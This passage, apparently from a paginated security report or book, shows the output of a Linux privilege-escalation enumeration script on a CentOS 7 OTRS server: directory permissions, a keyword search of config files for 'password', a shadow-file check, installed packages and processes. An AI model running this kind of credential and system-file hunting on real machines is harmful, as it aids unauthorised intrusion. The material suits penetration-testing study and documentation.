/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/ui-theme
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/ui-theme/images
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/jstree-theme
  drwxrwsr-x. 2 otrs apache 71 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/jstree-theme/default
  drwxrwsr-x. 2 otrs apache 22 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css/thirdparty/nvd3-1.7.1
  drwxrwsr-x. 4 otrs apache 4096 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/default/img
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/img/icons
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Agent/default/img/source
  drwxrws---. 2 apache apache 4096 Apr 9 19:53
/opt/otrs/var/httpd/htdocs/skins/Agent/default/css-cache
  drwxrwsr-x. 3 otrs apache 16 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/ivory
  drwxrwsr-x. 2 otrs apache 29 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/ivory/css
  drwxrwsr-x. 3 otrs apache 16 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/ivory-slim
  drwxrwsr-x. 2 otrs apache 29 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Agent/ivory-slim/css
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016 /opt/otrs/var/httpd/htdocs/skins/Customer
  drwxrwsr-x. 5 otrs apache 42 Apr 9 14:20 /opt/otrs/var/httpd/htdocs/skins/Customer/default
  drwxrwsr-x. 3 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Customer/default/css
  drwxrwsr-x. 5 otrs apache 58 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Customer/default/css/thirdparty
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Customer/default/css/thirdparty/fontawesome
  drwxrwsr-x. 3 otrs apache 39 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Customer/default/css/thirdparty/ui-theme

## Page 213

drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Customer/default/css/thirdparty/ui-theme/images
  drwxrwsr-x. 3 otrs apache 20 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Customer/default/css/thirdparty/jstree-theme
  drwxrwsr-x. 2 otrs apache 65 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Customer/default/css/thirdparty/jstree-theme/default
  drwxrwsr-x. 2 otrs apache 87 Feb 5 2016
/opt/otrs/var/httpd/htdocs/skins/Customer/default/img
  drwxrws--- 2 apache apache 116 Apr 9 14:21
/opt/otrs/var/httpd/htdocs/skins/Customer/default/css-cache
  drwxrwsr-x. 2 otrs apache 6 Feb 5 2016 /opt/otrs/var/spool
  drwxrwsr-x. 2 otrs apache 4096 Feb 5 2016 /opt/otrs/var/stats
  drwxrwsr-x. 3 otrs apache 21 Feb 5 2016 /opt/otrs/var/processes
  drwxrwsr-x. 2 otrs apache 6 Feb 5 2016 /opt/otrs/var/processes/examples
  drwxrwsr-x. 2 otrs apache 6 Feb 5 2016 /opt/otrs/var/sessions
  drwxrwsr-x. 2 otrs apache 6 Feb 5 2016 /opt/otrs/var/article
  drwxrws---. 3 otrs apache 45 Feb 5 2016 /opt/otrs/var/run
  drwxrws---. 3 otrs apache 22 Feb 5 2016 /opt/otrs/var/run/Daemon
  drwxrws---. 2 otrs apache 6 Apr 9 23:05 /opt/otrs/var/run/Daemon/Scheduler

[+] Logs containing keyword 'password'

[+] Config files containing keyword 'password'
  /etc/pki/tls/openssl.cnf:# input_password = secret
  /etc/pki/tls/openssl.cnf:# output_password = secret
  /etc/pki/tls/openssl.cnf:challengePassword            = A challenge password
  /etc/dnsmasq.conf:#dhcp-option=encap:175, 191, pass # iSCSI password
  /etc/security/pwquality.conf:# Configuration for systemwide password quality limits
  /etc/security/pwquality.conf:# Number of characters in the new password that must not be
present in the
  /etc/security/pwquality.conf:# old password.
  /etc/security/pwquality.conf:# Minimum acceptable size for the new password (plus one if
  /etc/security/pwquality.conf:# The maximum credit for having digits in the new password. If less
than 0
  /etc/security/pwquality.conf:# it is the minimum number of digits in the new password.
  /etc/security/pwquality.conf:# The maximum credit for having uppercase characters in the new
password.
  /etc/security/pwquality.conf:# password.
  /etc/security/pwquality.conf:# The maximum credit for having lowercase characters in the new
password.
  /etc/security/pwquality.conf:# password.
  /etc/security/pwquality.conf:# The maximum credit for having other characters in the new
password.
  /etc/security/pwquality.conf:# password.
  /etc/security/pwquality.conf:# password (digits, uppercase, lowercase, others).
  /etc/security/pwquality.conf:# The maximum number of allowed consecutive same characters in
the new password.
  /etc/security/pwquality.conf:# new password.
  /etc/postfix/main.cf:# NOTE: if you use this feature for accounts not in the UNIX password
  /etc/postfix/main.cf:# NOTE: if you use this feature for accounts not in the UNIX password
  /etc/postfix/main.cf:# NOTE: if you use this feature for accounts not in the UNIX password

## Page 214

[+] Shadow File (Privileged)

[*] ENUMERATING PROCESSES AND APPLICATIONS...



 /etc/postfix/main.cf:# NOTE: if you use this feature for accounts not in the UNIX password
  /etc/postfix/main.cf:# NOTE: if you use this feature for accounts not in the UNIX password
  /etc/postfix/main.cf:# NOTE: if you use this feature for accounts not in the UNIX password

[+] Shadow File (Privileged)

[*] ENUMERATING PROCESSES AND APPLICATIONS...

[+] Installed Packages
  GeoIP-1.5.0-9.el7.x86_64
  NetworkManager-1.0.6-27.el7.x86_64
  NetworkManager-libnm-1.0.6-27.el7.x86_64
  NetworkManager-tui-1.0.6-27.el7.x86_64
  acl-2.2.51-12.el7.x86_64
  aic94xx-firmware-30-6.el7.noarch
  alsa-firmware-1.0.28-2.el7.noarch
  alsa-lib-1.0.28-2.el7.x86_64
  alsa-tools-firmware-1.0.28-2.el7.x86_64
  apr-1.4.8-3.el7.x86_64
  apr-util-1.5.2-6.el7.x86_64
  audit-2.4.1-5.el7.x86_64
  audit-libs-2.4.1-5.el7.x86_64
  audit-libs-python-2.4.1-5.el7.x86_64
  authconfig-6.2.8-10.el7.x86_64
  avahi-autoipd-0.6.31-15.el7.x86_64
  avahi-libs-0.6.31-15.el7.x86_64
  basesystem-10.0-7.el7.centos.noarch
  bash-4.2.46-19.el7.x86_64
  bind-libs-lite-9.9.4-29.el7_2.2.x86_64
  bind-license-9.9.4-29.el7_2.2.noarch
  binutils-2.23.52.0.1-55.el7.x86_64
  biosdevname-0.6.2-1.el7.x86_64
  btrfs-progs-3.19.1-1.el7.x86_64
  bzip2-1.0.6-13.el7.x86_64
  bzip2-libs-1.0.6-13.el7.x86_64
  ca-certificates-2015.2.4-71.el7.noarch
  centos-logos-70.0.6-3.el7.centos.noarch
  centos-release-7-2.1511.el7.centos.2.10.x86_64
  checkpolicy-2.1.12-6.el7.x86_64
  chkconfig-1.3.61-5.el7.x86_64
  coreutils-8.22-15.el7.x86_64
  cpio-2.11-24.el7.x86_64
  cracklib-2.9.0-11.el7.x86_64
  cracklib-dicts-2.9.0-11.el7.x86_64

## Page 215

cronie-1.4.11-14.el7.x86_64
cronie-anacron-1.4.11-14.el7.x86_64
crontabs-1.11-6.20121102git.el7.noarch
cryptsetup-libs-1.6.7-1.el7.x86_64
curl-7.29.0-25.el7.centos.x86_64
cyrus-sasl-lib-2.1.26-19.2.el7.x86_64
dbus-1.6.12-13.el7.x86_64
dbus-glib-0.100-7.el7.x86_64
dbus-libs-1.6.12-13.el7.x86_64
dbus-python-1.1.1-9.el7.x86_64
device-mapper-1.02.107-5.el7.x86_64
device-mapper-event-1.02.107-5.el7.x86_64
device-mapper-event-libs-1.02.107-5.el7.x86_64
device-mapper-libs-1.02.107-5.el7.x86_64
device-mapper-persistent-data-0.5.5-1.el7.x86_64
dhclient-4.2.5-42.el7.centos.x86_64
dhcp-common-4.2.5-42.el7.centos.x86_64
dhcp-libs-4.2.5-42.el7.centos.x86_64
diffutils-3.3-4.el7.x86_64
dmidecode-2.12-9.el7.x86_64
dnsmasq-2.66-14.el7_1.x86_64
dracut-033-360.el7_2.x86_64
dracut-config-rescue-033-360.el7_2.x86_64
dracut-network-033-360.el7_2.x86_64
e2fsprogs-1.42.9-7.el7.x86_64
e2fsprogs-libs-1.42.9-7.el7.x86_64
ebtables-2.0.10-13.el7.x86_64
elfutils-libelf-0.163-3.el7.x86_64
elfutils-libs-0.163-3.el7.x86_64
epel-release-7-5.noarch
ethtool-3.15-2.el7.x86_64
expat-2.1.0-8.el7.x86_64
file-5.11-31.el7.x86_64
file-libs-5.11-31.el7.x86_64
filesystem-3.2-20.el7.x86_64
findutils-4.5.11-5.el7.x86_64
fipscheck-1.4.1-5.el7.x86_64
fipscheck-lib-1.4.1-5.el7.x86_64
firewalld-0.3.9-14.el7.noarch
fontconfig-2.10.95-7.el7.x86_64
fontpackages-filesystem-1.44-8.el7.noarch
freetype-2.4.11-11.el7.x86_64
fxload-2002_04_11-16.el7.x86_64
gawk-4.0.2-4.el7.x86_64
gd-2.0.35-26.el7.x86_64
gdbm-1.10-8.el7.x86_64
gdbm-devel-1.10-8.el7.x86_64
gettext-0.18.2.1-4.el7.x86_64
gettext-libs-0.18.2.1-4.el7.x86_64
glib-networking-2.42.0-1.el7.x86_64
glib2-2.42.2-5.el7.x86_64

## Page 216

glibc-2.17-106.el7_2.1.x86_64
glibc-common-2.17-106.el7_2.1.x86_64
glibc-devel-2.17-106.el7_2.1.x86_64
glibc-headers-2.17-106.el7_2.1.x86_64
gmp-6.0.0-12.el7_1.x86_64
gnupg2-2.0.22-3.el7.x86_64
gnutls-3.3.8-14.el7_2.x86_64
gobject-introspection-1.42.0-1.el7.x86_64
gperftools-libs-2.4-7.el7.x86_64
gpg-pubkey-352c64e5-52ae6884
gpg-pubkey-f4a80eb5-53a7ff4b
gpgme-1.3.2-5.el7.x86_64
gpm-libs-1.20.7-5.el7.x86_64
grep-2.20-2.el7.x86_64
groff-base-1.22.2-8.el7.x86_64
grub2-2.02-0.34.el7.centos.x86_64
grub2-tools-2.02-0.34.el7.centos.x86_64
grubby-8.28-17.el7.x86_64
gsettings-desktop-schemas-3.14.2-1.el7.x86_64
gzip-1.5-8.el7.x86_64
hardlink-1.0-19.el7.x86_64
hostname-3.13-3.el7.x86_64
httpd-2.4.6-40.el7.centos.x86_64
httpd-tools-2.4.6-40.el7.centos.x86_64
hwdata-0.252-8.1.el7.x86_64
info-5.1-4.el7.x86_64
initscripts-9.49.30-1.el7.x86_64
iproute-3.10.0-54.el7.x86_64
iprutils-2.4.8-1.el7.x86_64
iptables-1.4.21-16.el7.x86_64
iputils-20121221-7.el7.x86_64
irqbalance-1.0.7-5.el7.x86_64
ivtv-firmware-20080701-26.el7.noarch
iwl100-firmware-39.31.5.1-43.el7.noarch
iwl1000-firmware-39.31.5.1-43.el7.noarch
iwl105-firmware-18.168.6.1-43.el7.noarch
iwl135-firmware-18.168.6.1-43.el7.noarch
iwl2000-firmware-18.168.6.1-43.el7.noarch
iwl2030-firmware-18.168.6.1-43.el7.noarch
iwl3160-firmware-22.0.7.0-43.el7.noarch
iwl3945-firmware-15.32.2.9-43.el7.noarch
iwl4965-firmware-228.61.2.24-43.el7.noarch
iwl5000-firmware-8.83.5.1_1-43.el7.noarch
iwl5150-firmware-8.24.2.2-43.el7.noarch
iwl6000-firmware-9.221.4.1-43.el7.noarch
iwl6000g2a-firmware-17.168.5.3-43.el7.noarch
iwl6000g2b-firmware-17.168.5.2-43.el7.noarch
iwl6050-firmware-41.28.5.1-43.el7.noarch
iwl7260-firmware-22.0.7.0-43.el7.noarch
jansson-2.4-6.el7.x86_64
json-c-0.11-4.el7_0.x86_64

## Page 217

kbd-1.15.5-11.el7.x86_64
kbd-legacy-1.15.5-11.el7.noarch
kbd-misc-1.15.5-11.el7.noarch
kernel-3.10.0-229.el7.x86_64
kernel-3.10.0-327.4.5.el7.x86_64
kernel-headers-3.10.0-327.4.5.el7.x86_64
kernel-tools-3.10.0-327.4.5.el7.x86_64
kernel-tools-libs-3.10.0-327.4.5.el7.x86_64
kexec-tools-2.0.7-38.el7.x86_64
keyutils-libs-1.5.8-3.el7.x86_64
kmod-20-5.el7.x86_64
kmod-libs-20-5.el7.x86_64
kpartx-0.4.9-85.el7.x86_64
krb5-libs-1.13.2-10.el7.x86_64
less-458-9.el7.x86_64
libICE-1.0.9-2.el7.x86_64
libSM-1.2.2-2.el7.x86_64
libX11-1.6.3-2.el7.x86_64
libX11-common-1.6.3-2.el7.noarch
libXau-1.0.8-2.1.el7.x86_64
libXcursor-1.1.14-2.1.el7.x86_64
libXext-1.3.3-3.el7.x86_64
libXfixes-5.0.1-2.1.el7.x86_64
libXi-1.7.4-2.el7.x86_64
libXinerama-1.1.3-2.1.el7.x86_64
libXmu-1.1.2-2.el7.x86_64
libXpm-3.5.11-3.el7.x86_64
libXrandr-1.4.2-2.el7.x86_64
libXrender-0.9.8-2.1.el7.x86_64
libXt-1.1.4-6.1.el7.x86_64
libXxf86misc-1.0.3-7.1.el7.x86_64
libXxf86vm-1.1.3-2.1.el7.x86_64
libacl-2.2.51-12.el7.x86_64
libaio-0.3.109-13.el7.x86_64
libassuan-2.1.0-3.el7.x86_64
libattr-2.4.46-12.el7.x86_64
libblkid-2.23.2-26.el7.x86_64
libcap-2.22-8.el7.x86_64
libcap-ng-0.7.5-4.el7.x86_64
libcgroup-0.41-8.el7.x86_64
libcom_err-1.42.9-7.el7.x86_64
libcroco-0.6.8-5.el7.x86_64
libcurl-7.29.0-25.el7.centos.x86_64
libdaemon-0.14-7.el7.x86_64
libdb-5.3.21-19.el7.x86_64
libdb-devel-5.3.21-19.el7.x86_64
libdb-utils-5.3.21-19.el7.x86_64
libdnet-1.12-13.1.el7.x86_64
libdrm-2.4.60-3.el7.x86_64
libedit-3.0-12.20121213cvs.el7.x86_64
libestr-0.1.9-2.el7.x86_64

## Page 218

libffi-3.0.13-16.el7.x86_64
libgcc-4.8.5-4.el7.x86_64
libgcrypt-1.5.3-12.el7_1.1.x86_64
libgomp-4.8.5-4.el7.x86_64
libgpg-error-1.12-3.el7.x86_64
libgudev1-219-19.el7.x86_64
libicu-50.1.2-15.el7.x86_64
libidn-1.28-4.el7.x86_64
libjpeg-turbo-1.2.90-5.el7.x86_64
libmnl-1.0.3-7.el7.x86_64
libmodman-2.0.1-8.el7.x86_64
libmount-2.23.2-26.el7.x86_64
libmspack-0.5-0.4.alpha.el7.x86_64
libndp-1.2-4.el7.x86_64
libnetfilter_conntrack-1.0.4-2.el7.x86_64
libnfnetlink-1.0.1-4.el7.x86_64
libnl3-3.2.21-10.el7.x86_64
libnl3-cli-3.2.21-10.el7.x86_64
libpcap-1.5.3-8.el7.x86_64
libpciaccess-0.13.4-2.el7.x86_64
libpipeline-1.2.3-3.el7.x86_64
libpng-1.5.13-7.el7_2.x86_64
libproxy-0.4.11-8.el7.x86_64
libpwquality-1.2.3-4.el7.x86_64
libselinux-2.2.2-6.el7.x86_64
libselinux-python-2.2.2-6.el7.x86_64
libselinux-utils-2.2.2-6.el7.x86_64
libsemanage-2.1.10-18.el7.x86_64
libsemanage-python-2.1.10-18.el7.x86_64
libsepol-2.1.9-3.el7.x86_64
libsoup-2.48.1-3.el7.x86_64
libss-1.42.9-7.el7.x86_64
libssh2-1.4.3-10.el7.x86_64
libstdc++-4.8.5-4.el7.x86_64
libsysfs-2.1.0-16.el7.x86_64
libtasn1-3.8-2.el7.x86_64
libteam-1.17-5.el7.x86_64
libunistring-0.9.3-9.el7.x86_64
libunwind-1.1-5.el7.x86_64
libuser-0.60-7.el7_1.x86_64
libutempter-1.1.6-4.el7.x86_64
libuuid-2.23.2-26.el7.x86_64
libverto-0.2.5-4.el7.x86_64
libxcb-1.11-4.el7.x86_64
libxml2-2.9.1-6.el7_2.2.x86_64
libxslt-1.1.28-5.el7.x86_64
linux-firmware-20150904-43.git6ebf5d5.el7.noarch
logrotate-3.8.6-7.el7_2.x86_64
lsscsi-0.27-3.el7.x86_64
lua-5.1.4-14.el7.x86_64
lvm2-2.02.130-5.el7.x86_64

## Page 219

lvm2-libs-2.02.130-5.el7.x86_64
lzo-2.06-8.el7.x86_64
mailcap-2.1.41-2.el7.noarch
make-3.82-21.el7.x86_64
man-db-2.6.3-9.el7.x86_64
mariadb-5.5.44-2.el7.centos.x86_64
mariadb-libs-5.5.44-2.el7.centos.x86_64
mariadb-server-5.5.44-2.el7.centos.x86_64
microcode_ctl-2.1-12.el7.x86_64
mod_perl-2.0.8-10.20140624svn1602105.el7.x86_64
mozjs17-17.0.0-12.el7.x86_64
ncurses-5.9-13.20130511.el7.x86_64
ncurses-base-5.9-13.20130511.el7.noarch
ncurses-libs-5.9-13.20130511.el7.x86_64
net-tools-2.0-0.17.20131004git.el7.x86_64
nettle-2.7.1-4.el7.x86_64
newt-0.52.15-4.el7.x86_64
newt-python-0.52.15-4.el7.x86_64
nginx-1.6.3-8.el7.x86_64
nginx-filesystem-1.6.3-8.el7.noarch
nspr-4.10.8-2.el7_1.x86_64
nss-3.19.1-19.el7_2.x86_64
nss-softokn-3.16.2.3-13.el7_1.x86_64
nss-softokn-freebl-3.16.2.3-13.el7_1.x86_64
nss-sysinit-3.19.1-19.el7_2.x86_64
nss-tools-3.19.1-19.el7_2.x86_64
nss-util-3.19.1-4.el7_1.x86_64
numactl-libs-2.0.9-5.el7_1.x86_64
open-vm-tools-9.10.2-4.el7.x86_64
openldap-2.4.40-8.el7.x86_64
openssh-6.6.1p1-23.el7_2.x86_64
openssh-clients-6.6.1p1-23.el7_2.x86_64
openssh-server-6.6.1p1-23.el7_2.x86_64
openssl-1.0.1e-51.el7_2.2.x86_64
openssl-libs-1.0.1e-51.el7_2.2.x86_64
os-prober-1.58-5.el7.x86_64
p11-kit-0.20.7-3.el7.x86_64
p11-kit-trust-0.20.7-3.el7.x86_64
pam-1.1.8-12.el7_1.1.x86_64
parted-3.1-23.el7.x86_64
passwd-0.79-4.el7.x86_64
pciutils-libs-3.2.1-4.el7.x86_64
pcre-8.32-15.el7.x86_64
perl-5.16.3-286.el7.x86_64
perl-AppConfig-1.66-20.el7.noarch
perl-Archive-Tar-1.92-2.el7.noarch
perl-Archive-Zip-1.30-11.el7.noarch
perl-Authen-SASL-2.15-10.el7.noarch
perl-BSD-Resource-1.29.07-1.el7.x86_64
perl-Business-ISBN-2.06-2.el7.noarch
perl-Business-ISBN-Data-20120719.001-2.el7.noarch

## Page 220

perl-CGI-3.63-4.el7.noarch
perl-Carp-1.26-244.el7.noarch
perl-Class-Mix-0.005-10.el7.noarch
perl-Compress-Raw-Bzip2-2.061-3.el7.x86_64
perl-Compress-Raw-Zlib-2.061-4.el7.x86_64
perl-Convert-ASN1-0.26-4.el7.noarch
perl-Crypt-Eksblowfish-0.009-11.el7.x86_64
perl-Crypt-SSLeay-0.64-5.el7.x86_64
perl-DBD-MySQL-4.023-5.el7.x86_64
perl-DBD-Pg-2.19.3-4.el7.x86_64
perl-DBI-1.627-4.el7.x86_64
perl-Data-Dumper-2.145-3.el7.x86_64
perl-Digest-1.17-245.el7.noarch
perl-Digest-HMAC-1.03-5.el7.noarch
perl-Digest-MD5-2.52-3.el7.x86_64
perl-Digest-SHA-5.85-3.el7.x86_64
perl-Encode-2.51-7.el7.x86_64
perl-Encode-HanExtra-0.23-10.el7.x86_64
perl-Encode-Locale-1.03-5.el7.noarch
perl-Exporter-5.68-3.el7.noarch
perl-ExtUtils-Install-1.58-286.el7.noarch
perl-ExtUtils-MakeMaker-6.68-3.el7.noarch
perl-ExtUtils-Manifest-1.61-244.el7.noarch
perl-ExtUtils-ParseXS-3.18-2.el7.noarch
perl-FCGI-0.74-8.el7.x86_64
perl-File-Listing-6.04-7.el7.noarch
perl-File-Path-2.09-2.el7.noarch
perl-File-Temp-0.23.01-3.el7.noarch
perl-Filter-1.49-3.el7.x86_64
perl-GSSAPI-0.28-9.el7.x86_64
perl-Getopt-Long-2.40-2.el7.noarch
perl-HTML-Parser-3.71-4.el7.x86_64
perl-HTML-Tagset-3.20-15.el7.noarch
perl-HTTP-Cookies-6.01-5.el7.noarch
perl-HTTP-Daemon-6.01-5.el7.noarch
perl-HTTP-Date-6.02-8.el7.noarch
perl-HTTP-Message-6.06-6.el7.noarch
perl-HTTP-Negotiate-6.01-5.el7.noarch
perl-HTTP-Tiny-0.033-3.el7.noarch
perl-IO-Compress-2.061-2.el7.noarch
perl-IO-HTML-1.00-2.el7.noarch
perl-IO-Socket-IP-0.21-4.el7.noarch
perl-IO-Socket-SSL-1.94-3.el7.noarch
perl-IO-Zlib-1.10-286.el7.noarch
perl-Image-Base-1.07-23.el7.noarch
perl-Image-Info-1.33-3.el7.noarch
perl-Image-Xbm-1.08-21.el7.noarch
perl-Image-Xpm-1.09-21.el7.noarch
perl-JSON-2.59-2.el7.noarch
perl-JSON-XS-3.01-2.el7.x86_64
perl-LDAP-0.56-3.el7.noarch

## Page 221

perl-LWP-MediaTypes-6.02-2.el7.noarch
perl-Linux-Pid-0.04-18.el7.x86_64
perl-Mail-IMAPClient-3.37-1.el7.noarch
perl-Net-DNS-0.72-5.el7.x86_64
perl-Net-Daemon-0.48-5.el7.noarch
perl-Net-HTTP-6.06-2.el7.noarch
perl-Net-LibIDN-0.12-15.el7.x86_64
perl-Net-SSLeay-1.55-3.el7.x86_64
perl-Package-Constants-0.02-286.el7.noarch
perl-Params-Classify-0.013-7.el7.x86_64
perl-Parse-RecDescent-1.967009-5.el7.noarch
perl-PathTools-3.40-5.el7.x86_64
perl-PlRPC-0.2020-14.el7.noarch
perl-Pod-Escapes-1.04-286.el7.noarch
perl-Pod-POM-0.27-10.el7.noarch
perl-Pod-Perldoc-3.20-4.el7.noarch
perl-Pod-Simple-3.28-4.el7.noarch
perl-Pod-Usage-1.63-3.el7.noarch
perl-Scalar-List-Utils-1.27-248.el7.x86_64
perl-Socket-2.010-3.el7.x86_64
perl-Storable-2.45-3.el7.x86_64
perl-Sys-Syslog-0.33-3.el7.x86_64
perl-Template-Toolkit-2.24-5.el7.x86_64
perl-Test-Harness-3.28-3.el7.noarch
perl-Text-CSV_XS-1.00-3.el7.x86_64
perl-Text-ParseWords-3.29-4.el7.noarch
perl-Text-Soundex-3.04-4.el7.x86_64
perl-Text-Unidecode-0.04-20.el7.noarch
perl-Time-HiRes-1.9725-3.el7.x86_64
perl-Time-Local-1.2300-2.el7.noarch
perl-Time-Piece-1.20.1-286.el7.x86_64
perl-TimeDate-2.30-2.el7.noarch
perl-Types-Serialiser-1.0-1.el7.noarch
perl-URI-1.60-9.el7.noarch
perl-WWW-RobotRules-6.02-5.el7.noarch
perl-XML-Filter-BufferText-1.01-17.el7.noarch
perl-XML-LibXML-2.0018-5.el7.x86_64
perl-XML-LibXSLT-1.80-4.el7.x86_64
perl-XML-NamespaceSupport-1.11-10.el7.noarch
perl-XML-Parser-2.41-10.el7.x86_64
perl-XML-SAX-0.99-9.el7.noarch
perl-XML-SAX-Base-1.08-7.el7.noarch
perl-XML-SAX-Writer-0.53-4.el7.noarch
perl-XML-Simple-2.20-5.el7.noarch
perl-YAML-LibYAML-0.54-1.el7.x86_64
perl-common-sense-3.6-4.el7.noarch
perl-constant-1.27-2.el7.noarch
perl-devel-5.16.3-286.el7.x86_64
perl-libs-5.16.3-286.el7.x86_64
perl-libwww-perl-6.05-2.el7.noarch
perl-macros-5.16.3-286.el7.x86_64

## Page 222

perl-parent-0.225-244.el7.noarch
perl-podlators-2.5.1-3.el7.noarch
perl-threads-1.87-4.el7.x86_64
perl-threads-shared-1.43-6.el7.x86_64
perl-version-0.99.07-2.el7.x86_64
pinentry-0.8.1-14.el7.x86_64
pkgconfig-0.27.1-4.el7.x86_64
plymouth-0.8.9-0.24.20140113.el7.centos.x86_64
plymouth-core-libs-0.8.9-0.24.20140113.el7.centos.x86_64
plymouth-scripts-0.8.9-0.24.20140113.el7.centos.x86_64
policycoreutils-2.2.5-20.el7.x86_64
policycoreutils-python-2.2.5-20.el7.x86_64
polkit-0.112-5.el7.x86_64
polkit-pkla-compat-0.1-4.el7.x86_64
popt-1.13-16.el7.x86_64
postfix-2.10.1-6.el7.x86_64
postgresql-libs-9.2.14-1.el7_1.x86_64
ppp-2.4.5-33.el7.x86_64
procps-ng-3.3.10-3.el7.x86_64
pth-2.0.7-23.el7.x86_64
pygobject3-base-3.14.0-3.el7.x86_64
pygpgme-0.3-9.el7.x86_64
pyliblzma-0.5.3-11.el7.x86_64
pyparsing-1.5.6-9.el7.noarch
python-2.7.5-34.el7.x86_64
python-IPy-0.75-6.el7.noarch
python-backports-1.0-8.el7.x86_64
python-backports-ssl_match_hostname-3.4.0.2-4.el7.noarch
python-configobj-4.7.2-7.el7.noarch
python-decorator-3.4.0-3.el7.noarch
python-iniparse-0.4-9.el7.noarch
python-libs-2.7.5-34.el7.x86_64
python-perf-3.10.0-327.4.5.el7.x86_64
python-pycurl-7.19.0-17.el7.x86_64
python-pyudev-0.15-7.el7.noarch
python-setuptools-0.9.8-4.el7.noarch
python-slip-0.4.0-2.el7.noarch
python-slip-dbus-0.4.0-2.el7.noarch
python-urlgrabber-3.10-7.el7.noarch
pyxattr-0.5.1-5.el7.x86_64
qrencode-libs-3.4.1-3.el7.x86_64
rdma-7.2_4.1_rc6-2.el7.noarch
readline-6.2-9.el7.x86_64
rootfiles-8.1-11.el7.noarch
rpm-4.11.3-17.el7.x86_64
rpm-build-libs-4.11.3-17.el7.x86_64
rpm-libs-4.11.3-17.el7.x86_64
rpm-python-4.11.3-17.el7.x86_64
rsyslog-7.4.7-12.el7.x86_64
sed-4.2.2-5.el7.x86_64
selinux-policy-3.13.1-60.el7.noarch

## Page 223

selinux-policy-targeted-3.13.1-60.el7.noarch
  setools-libs-3.3.7-46.el7.x86_64
  setup-2.8.71-6.el7.noarch
  shadow-utils-4.1.5.1-18.el7.x86_64
  shared-mime-info-1.1-9.el7.x86_64
  slang-2.2.4-11.el7.x86_64
  snappy-1.1.0-3.el7.x86_64
  sqlite-3.7.17-8.el7.x86_64
  sudo-1.8.6p7-16.el7.x86_64
  systemd-219-19.el7.x86_64
  systemd-libs-219-19.el7.x86_64
  systemd-sysv-219-19.el7.x86_64
  systemtap-sdt-devel-2.8-10.el7.x86_64
  sysvinit-tools-2.88-14.dsf.el7.x86_64
  tar-1.26-29.el7.x86_64
  tcp_wrappers-libs-7.6-77.el7.x86_64
  teamd-1.17-5.el7.x86_64
  trousers-0.3.13-1.el7.x86_64
  tuned-2.5.1-4.el7_2.1.noarch
  tzdata-2015g-1.el7.noarch
  ustr-1.0.4-16.el7.x86_64
  util-linux-2.23.2-26.el7.x86_64
  vim-common-7.4.160-1.el7.x86_64
  vim-enhanced-7.4.160-1.el7.x86_64
  vim-filesystem-7.4.160-1.el7.x86_64
  vim-minimal-7.4.160-1.el7.x86_64
  virt-what-1.13-6.el7.x86_64
  wget-1.14-10.el7_0.1.x86_64
  which-2.20-7.el7.x86_64
  wpa_supplicant-2.0-17.el7_1.x86_64
  xfsprogs-3.2.2-2.el7.x86_64
  xorg-x11-server-utils-7.7-14.el7.x86_64
  xz-5.1.2-12alpha.el7.x86_64
  xz-libs-5.1.2-12alpha.el7.x86_64
  yum-3.4.3-132.el7.centos.0.1.noarch
  yum-metadata-parser-1.1.4-10.el7.x86_64
  yum-plugin-fastestmirror-1.1.31-34.el7.noarch
  zlib-1.2.7-15.el7.x86_64

[+] Current processes
  USER PID START TIME COMMAND
  root 1 13:34 0:03 /usr/lib/systemd/systemd
  root 2 13:34 0:00 [kthreadd]
  root 3 13:34 0:00 [ksoftirqd/0]
  root 7 13:34 0:00 [migration/0]
  root 8 13:34 0:00 [rcu_bh]
  root 9 13:34 0:00 [rcuob/0]
  root 10 13:34 0:09 [rcu_sched]
  root 11 13:34 0:06 [rcuos/0]
  root 12 13:34 0:02 [watchdog/0]
  root 13 13:34 0:00 [khelper]

## Page 224

root 14 13:34 0:00 [kdevtmpfs]
root 15 13:34 0:00 [netns]
root 16 13:34 0:00 [perf]
root 17 13:34 0:00 [writeback]
root 18 13:34 0:00 [kintegrityd]
root 19 13:34 0:00 [bioset]
root 20 13:34 0:00 [kblockd]
root 21 13:34 0:00 [md]
root 26 13:34 0:00 [khungtaskd]
root 27 13:34 0:17 [kswapd0]
root 28 13:34 0:00 [ksmd]
root 29 13:34 0:00 [khugepaged]
root 30 13:34 0:00 [fsnotify_mark]
root 31 13:34 0:00 [crypto]
root 39 13:34 0:00 [kthrotld]
root 41 13:34 0:00 [kmpath_rdacd]
root 42 13:34 0:00 [kpsmoused]
root 44 13:34 0:00 [ipv6_addrconf]
root 63 13:34 0:00 [deferwq]
root 94 13:34 0:00 [kauditd]
root 260 13:34 0:00 [mpt_poll_0]
root 261 13:34 0:00 [ata_sff]
root 263 13:34 0:00 [mpt/0]
root 264 13:34 0:00 [events_power_ef]
root 279 13:34 0:00 [scsi_eh_0]
root 280 13:34 0:00 [scsi_tmf_0]
root 281 13:34 0:00 [scsi_eh_1]
root 284 13:34 0:00 [scsi_tmf_1]
root 286 13:34 0:00 [scsi_eh_2]
root 287 13:34 0:00 [scsi_tmf_2]
root 289 13:34 0:00 [ttm_swap]
root 358 13:34 0:00 [kdmflush]
root 359 13:34 0:00 [bioset]
